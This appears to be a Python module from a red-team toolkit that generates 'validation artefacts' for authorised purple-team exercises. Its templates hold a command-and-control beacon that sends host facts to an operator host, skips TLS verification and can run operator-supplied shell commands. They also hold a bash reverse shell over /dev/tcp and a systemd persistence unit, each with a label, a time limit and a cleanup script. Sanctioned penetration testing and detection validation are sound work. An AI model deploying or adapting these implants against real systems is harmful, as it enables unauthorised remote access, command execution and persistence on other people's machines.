"""Validation artefacts for depth-of-access exercises.

What this generates is deliberately *not* a stealth implant. Every artefact:

  * carries a visible label (`RS-VALIDATION-<engagement>`) in its filename, its
    process title and its beacon traffic, so the SOC can grep for it;
  * has a hard TTL and exits on its own;
  * self-deletes on exit and ships with a `cleanup.sh` that removes everything;
  * talks only to the operator host you specify.

That combination is what makes it usable in a real purple-team exercise: the
question being answered is "how deep could an attacker get, and would you see
it?", not "can we hide". A labelled, expiring channel produces better detection
telemetry than a stealthy one, because the SOC knows what to look for and can
measure whether they caught it.
"""
from __future__ import annotations

import stat
import textwrap
from dataclasses import dataclass, field
from pathlib import Path
from typing import Dict, List


BEACON_TEMPLATE = '''#!/usr/bin/env python3
"""RS-VALIDATION beacon — authorised depth-of-access check.

Engagement : {engagement}
Campaign   : {campaign_id}
Operator   : {operator_host}:{operator_port}
TTL        : {ttl_minutes} minutes  (hard stop, then self-delete)
Label      : {label}

This file is intentionally obvious. It reports basic host facts to the operator
so the blue team can verify whether their EDR/SIEM caught an outbound channel.
It deletes itself on exit.
"""
import json
import os
import platform
import random
import socket
import ssl
import subprocess
import sys
import time

LABEL = {label!r}
OPERATOR_HOST = {operator_host!r}
OPERATOR_PORT = {operator_port}
USE_TLS = {use_tls!r}
HEARTBEAT = {heartbeat}
JITTER = {jitter}
TTL_SECONDS = {ttl_seconds}
ALLOW_SHELL = {allow_shell!r}
SELF_PATH = os.path.abspath(__file__)


def _facts():
    return {{
        "label": LABEL,
        "host": platform.node(),
        "user": os.environ.get("USER") or os.environ.get("USERNAME") or "?",
        "uid": os.getuid() if hasattr(os, "getuid") else -1,
        "os": platform.platform(),
        "kernel": platform.release(),
        "arch": platform.machine(),
        "cwd": os.getcwd(),
        "pid": os.getpid(),
    }}


def _run(cmd):
    try:
        out = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=20)
        return (out.stdout or "") + (out.stderr or "")
    except Exception as exc:
        return f"error: {{exc}}"


def _send(payload):
    raw = json.dumps(payload).encode()
    try:
        sock = socket.create_connection((OPERATOR_HOST, OPERATOR_PORT), timeout=10)
        if USE_TLS:
            ctx = ssl._create_unverified_context()
            sock = ctx.wrap_socket(sock, server_hostname=OPERATOR_HOST)
        sock.sendall(raw + b"\\n")
        sock.settimeout(10)
        reply = sock.recv(65536).decode(errors="replace")
        sock.close()
        return json.loads(reply) if reply.strip() else {{}}
    except Exception as exc:
        return {{"error": str(exc)}}


def _cleanup():
    try:
        if os.path.exists(SELF_PATH):
            os.remove(SELF_PATH)
    except Exception:
        pass


def main():
    started = time.time()
    print(f"[{{LABEL}}] validation beacon started -> {{OPERATOR_HOST}}:{{OPERATOR_PORT}}")
    while time.time() - started < TTL_SECONDS:
        reply = _send({{"type": "beacon", "facts": _facts(), "ts": time.time()}})
        command = (reply or {{}}).get("command", "")
        if command:
            if command.startswith("exec:"):
                if not ALLOW_SHELL:
                    _send({{"type": "result", "label": LABEL,
                            "output": "shell disabled for this session"}})
                else:
                    _send({{"type": "result", "label": LABEL,
                            "output": _run(command[5:])[:8000]}})
            elif command == "exit":
                break
        time.sleep(max(1, HEARTBEAT * (1 + random.uniform(-JITTER, JITTER))))
    _send({{"type": "bye", "label": LABEL, "ts": time.time()}})
    _cleanup()
    print(f"[{{LABEL}}] validation beacon finished and removed itself")


if __name__ == "__main__":
    main()
'''


SHELL_TEMPLATE = '''#!/usr/bin/env bash
# RS-VALIDATION reverse shell — authorised depth-of-access check.
# Engagement: {engagement}   TTL: {ttl_minutes}m   Label: {label}
# Use ONLY on hosts listed in the signed scope. It exits after the TTL.
echo "[{label}] reverse shell validation artefact" >&2
( sleep {ttl_seconds} && kill -9 $$ ) &
bash -i >& /dev/tcp/{operator_host}/{operator_port} 0>&1
'''


PERSISTENCE_UNIT = '''# RS-VALIDATION persistence test unit
# Engagement: {engagement}   Label: {label}
# Installs a *labelled, self-removing* unit so the blue team can test whether
# their autostart monitoring catches it. cleanup.sh removes it completely.
[Unit]
Description={label} detection validation (auto-removes after {ttl_minutes}m)

[Service]
Type=oneshot
ExecStart=/bin/sh -c 'echo "{label} $(date -Is) $(hostname)" >> /tmp/{label}.log; '
ExecStartPost=/bin/sh -c 'sleep {ttl_seconds}; systemctl disable --now {unit_name} 2>/dev/null; rm -f /etc/systemd/system/{unit_name}.service'

[Install]
WantedBy=multi-user.target
'''


CLEANUP_TEMPLATE = '''#!/usr/bin/env bash
# RS-VALIDATION cleanup — removes every artefact this engagement placed.
# Run this on the target after the exercise and attach the output as evidence.
set -uo pipefail
LABEL="{label}"
echo "[cleanup] removing $LABEL artefacts"

# 1. stop anything still running
pkill -f "$LABEL" 2>/dev/null && echo "  killed running beacon processes"

# 2. remove files
for f in /tmp/.$LABEL /tmp/$LABEL.log /tmp/$LABEL /var/tmp/.$LABEL \\
         /dev/shm/.$LABEL /root/.$LABEL /home/*/.$LABEL; do
  [ -e "$f" ] && rm -f "$f" && echo "  removed $f"
done

# 3. remove persistence
if [ -f /etc/systemd/system/$LABEL.service ]; then
  systemctl disable --now "$LABEL" 2>/dev/null
  rm -f "/etc/systemd/system/$LABEL.service"
  systemctl daemon-reload
  echo "  removed systemd unit"
fi
if crontab -l 2>/dev/null | grep -q "$LABEL"; then
  crontab -l 2>/dev/null | grep -v "$LABEL" | crontab -
  echo "  removed crontab entry"
fi
if grep -q "$LABEL" /root/.ssh/authorized_keys 2>/dev/null; then
  sed -i "/$LABEL/d" /root/.ssh/authorized_keys
  echo "  removed authorized_keys entry"
fi

# 4. verify
echo "[cleanup] remaining references:"
grep -rl "$LABEL" /tmp /var/tmp /dev/shm /etc/systemd/system /etc/cron.d 2>/dev/null || echo "  none"
'''


@dataclass
class Artefact:
    kind: str
    path: Path
    label: str
    description: str = ""
    requires_shell: bool = False

    def to_dict(self) -> Dict[str, str]:
        return {
            "kind": self.kind,
            "path": str(self.path),
            "label": self.label,
            "description": self.description,
        }


@dataclass
class PayloadSet:
    label: str
    outdir: Path
    artefacts: List[Artefact] = field(default_factory=list)

    def add(self, artefact: Artefact) -> Artefact:
        self.artefacts.append(artefact)
        return artefact

    def paths(self) -> List[Path]:
        return [a.path for a in self.artefacts]

    def to_dict(self) -> Dict[str, object]:
        return {"label": self.label, "outdir": str(self.outdir),
                "artefacts": [a.to_dict() for a in self.artefacts]}


def _write(path: Path, content: str, executable: bool = False) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(content, encoding="utf-8")
    if executable:
        path.chmod(path.stat().st_mode | stat.S_IXUSR | stat.S_IXGRP)
    return path


def build(
    outdir: Path,
    *,
    engagement: str,
    campaign_id: str,
    operator_host: str,
    operator_port: int,
    ttl_minutes: int = 30,
    heartbeat: int = 15,
    jitter: float = 0.3,
    use_tls: bool = True,
    allow_shell: bool = False,
    label_prefix: str = "RS-VALIDATION",
    include_shell: bool = False,
    include_persistence: bool = False,
) -> PayloadSet:
    """Generate the validation artefact set for one session."""
    label = f"{label_prefix}-{campaign_id}"
    ttl_seconds = max(60, ttl_minutes * 60)
    payloads = PayloadSet(label=label, outdir=outdir)
    outdir = Path(outdir)
    outdir.mkdir(parents=True, exist_ok=True)

    beacon = _write(
        outdir / f".{label}",
        BEACON_TEMPLATE.format(
            engagement=engagement, campaign_id=campaign_id,
            operator_host=operator_host, operator_port=operator_port,
            ttl_minutes=ttl_minutes, ttl_seconds=ttl_seconds, label=label,
            heartbeat=heartbeat, jitter=jitter, use_tls=use_tls, allow_shell=allow_shell,
        ),
        executable=True,
    )
    payloads.add(Artefact(
        kind="beacon", path=beacon, label=label,
        description="Labelled Python beacon: reports host facts, honours TTL, self-deletes.",
    ))

    if include_shell:
        shell = _write(
            outdir / f".{label}-shell.sh",
            SHELL_TEMPLATE.format(
                engagement=engagement, label=label, ttl_minutes=ttl_minutes,
                ttl_seconds=ttl_seconds, operator_host=operator_host,
                operator_port=operator_port,
            ),
            executable=True,
        )
        payloads.add(Artefact(
            kind="reverse_shell", path=shell, label=label, requires_shell=True,
            description="Bash reverse shell with a TTL watchdog; exits and dies automatically.",
        ))

    if include_persistence:
        unit_name = label.lower()
        unit = _write(
            outdir / f"{unit_name}.service",
            PERSISTENCE_UNIT.format(
                engagement=engagement, label=label, ttl_minutes=ttl_minutes,
                ttl_seconds=ttl_seconds, unit_name=unit_name,
            ),
        )
        payloads.add(Artefact(
            kind="persistence_unit", path=unit, label=label,
            description="Self-removing systemd unit for autostart-detection testing.",
        ))

    cleanup = _write(
        outdir / "cleanup.sh",
        CLEANUP_TEMPLATE.format(label=label),
        executable=True,
    )
    payloads.add(Artefact(
        kind="cleanup", path=cleanup, label=label,
        description="Removes every artefact and verifies no references remain.",
    ))

    readme = _write(
        outdir / "README.txt",
        textwrap.dedent(
            f"""\
            RS-VALIDATION artefact set
            --------------------------
            Engagement : {engagement}
            Campaign   : {campaign_id}
            Label      : {label}
            Operator   : {operator_host}:{operator_port}
            TTL        : {ttl_minutes} minutes

            Run the operator listener first:
                redstrike validation serve --workspace <engagement>

            Then, on the in-scope target only:
                python3 .{label}            # beacon
                ./{label}-shell.sh          # if shell was enabled

            After the exercise, ALWAYS run ./cleanup.sh and attach its output to the report.
            Everything here is labelled with {label} so the SOC can search for it.
            """
        ),
    )
    payloads.add(Artefact(kind="readme", path=readme, label=label, description="Usage notes."))
    return payloads
